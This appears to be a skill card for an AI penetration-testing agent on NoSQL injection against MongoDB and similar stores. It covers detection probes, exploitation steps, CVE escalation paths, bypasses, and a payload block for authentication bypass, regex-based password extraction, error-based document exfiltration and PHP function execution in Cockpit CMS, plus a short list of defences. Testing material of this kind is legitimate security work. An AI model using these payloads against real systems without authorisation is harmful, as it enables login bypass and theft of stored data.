---
name: nosql-injection
description: NoSQL injection — operator injection into MongoDB and similar document stores. Covers query-operator injection ($ne/$gt/$regex/$where) for authentication bypass and blind data extraction, and server-side JavaScript ($where/mapReduce) execution reaching RCE. Triggers: JSON query bodies, MongoDB/Couch/Redis backends, login or filter parameters that accept objects rather than scalars. Use when user input reaches a NoSQL query as structure instead of a plain value.
---

# nosql-injection — consolidated hunting skill

> **Consolidated skill (card-built).** Folded from the methodology/cards/vuln library; card sources are cited inline. The cards directory under the engagement tree is left intact.

# ═══ Technique cards (folded from methodology/cards/vuln) ═══

_1 technique card folded into this skill:_

- `nosql-injection.md`

## Cross-references (full text lives in the sibling skill)

- `login-bypass.md` — primary home: `auth-bypass` skill

## Cards

<!-- card:nosql-injection.md -->
### ▸ NoSQL Injection (MongoDB)
*source: `methodology/cards/vuln/nosql-injection.md`*

# NoSQL Injection (MongoDB)

`pentesting-web/nosql-injection.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/nosql-injection.md)

> Smuggling database operators or server-side JavaScript into NoSQL (MongoDB) queries via array/object parameters lets an attacker bypass authentication, brute-force secrets with regex/comparison oracles, read other collections, trigger error-based document exfiltration, and in some libraries reach function execution/RCE.

## Fire when you see (fingerprints)
- PHP params convertible to arrays: parameter[arrName]=foo (i.e. username[$ne]=1)
- JSON login/search bodies where username/password are objects rather than scalars
- Backends using find()/findOne() with user-controlled selector; Meteor methods forwarding selector to find() (Rocket.Chat listEmojiCustom)
- Mongoose populate({ match: req.query.x }) usage
- GraphQL resolvers forwarding args.filter into collection.find()
- Express with extended body/query parsers accepting bracket syntax; cookie-parser JSON cookies (j:{...})
- $where clauses built by string interpolation; self-hosted Mongo with server-side JS enabled


## Detection
- Auth bypass probes: username[$ne]=toto&password[$ne]=toto ; {"username":{"$ne":null},"password":{"$ne":null}}
- Operator tests via array params [$ne]/[$gt]/[$regex]/[$exists]
- Length discovery: password[$regex]=.{1}, .{3} ...
- Timing oracle: {"$where":"sleep(2000)||true"} or ';sleep(5000);'
- Error-based: inject throw new Error(JSON.stringify(this)) in $where if app leaks DB errors
- Use wordlist (cr0hn mongodb_nosqli.txt) and nosqli tools


## Exploitation
- Auth bypass with $ne/$gt/$regex/$exists on username+password
- $where tautology (server-side JS): admin' || 'a'=='a , ' || 1==1// , ' || 1==1%00
- Regex data extraction char-by-char: password[$regex]=^m , ^md , ^mdp ; or this.password.match(/^a.*$/)
- $lookup aggregation to read a different collection (only when aggregate() used, not find/findOne)
- Error-based full-document exfil via $where throw new Error(JSON.stringify(this)); paginate with if(this._id > '<last>')
- PHP $func operator in MongoLite (Cockpit CMS) -> arbitrary function execution: {"user":{"$func":"var_dump"}}
- Beating pre/post conditions: truthy kill clauses ' || 1 || 'x ; last-key-wins duplicate-key override in string-concatenated JSON filters
- Elasticsearch/OpenSearch Lucene query_string injection in search boxes


## Escalation
- Unauthenticated blind NoSQLi -> timing oracle -> document exfiltration (Rocket.Chat CVE-2023-28359)
- Mongoose populate().match $where injection -> search injection (CVE-2024-53900 top-level; CVE-2025-23061 $where nested under $or bypass)
- $func / server-side JS -> RCE (Cockpit CMS)


## Bypasses
- Null-byte terminators %00 to kill trailing clauses: ' || 1==1%00
- Duplicate-key last-key-wins override on permissive JSON parsers when filter assembled by string concat
- Case-insensitive default LIKE/regex handled by crafting regex anchors; .* wildcards
- CVE-2025-23061 nested $where under $or to bypass the CVE-2024-53900 fix


## Payloads
```
username[$ne]=1&password[$ne]=1
{"username":{"$ne":null},"password":{"$ne":null}}
username[$ne]=toto&password[$regex]=^mdp
admin' || 'a'=='a   /   ' || 1==1%00
{"$where":"this.username='bob' && this.password=='pwd'; throw new Error(JSON.stringify(this));"}
{"user":{"$func":"var_dump"}}
$lookup from:users pipeline $match password $regex ^.*
{"username":{"$in":["admin","4dm1n","root","administrator"]},"password":{"$gt":""}}
```


## Tools
- github.com/an0nlk/Nosql-MongoDB-injection-username-password-enumeration
- github.com/C4l1b4n/NoSQL-Attack-Suite
- github.com/ImKKingshuk/StealthNoSQL
- github.com/Charlie-belmer/nosqli
- cr0hn/nosqlinjection_wordlists (mongodb_nosqli.txt)


## Notes
- Duplicate-key and syntax tricks only apply when the app assembles the filter as a STRING first; they do NOT apply to end-to-end structured objects
- Defense: strip/reject keys starting with $ (sanitize req.body/query/params), disable server-side JS (--noscripting), prefer $expr/typed builders over $where, validate scalars with Joi/Ajv/Zod, allow-list GraphQL filter operators
- Blind extraction scripts provided for both JSON and PHP-array (password[$regex]) login forms using 302 redirect as the true oracle


## Diagrams to review (not in text)
- `../images/image (933).png` — Cockpit CMS screenshot (cockpit_auth_check) demonstrating the {"$func":"var_dump"} NoSQL injection reaching arbitrary PHP function execution via MongoLite — open to see the exact request and the var_dump output confirming function execution
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (933).png


## Related
- server-side-javascript-injection.md
- 9200-pentesting-elasticsearch.md
- orm-injection.md
- sql-injection

---

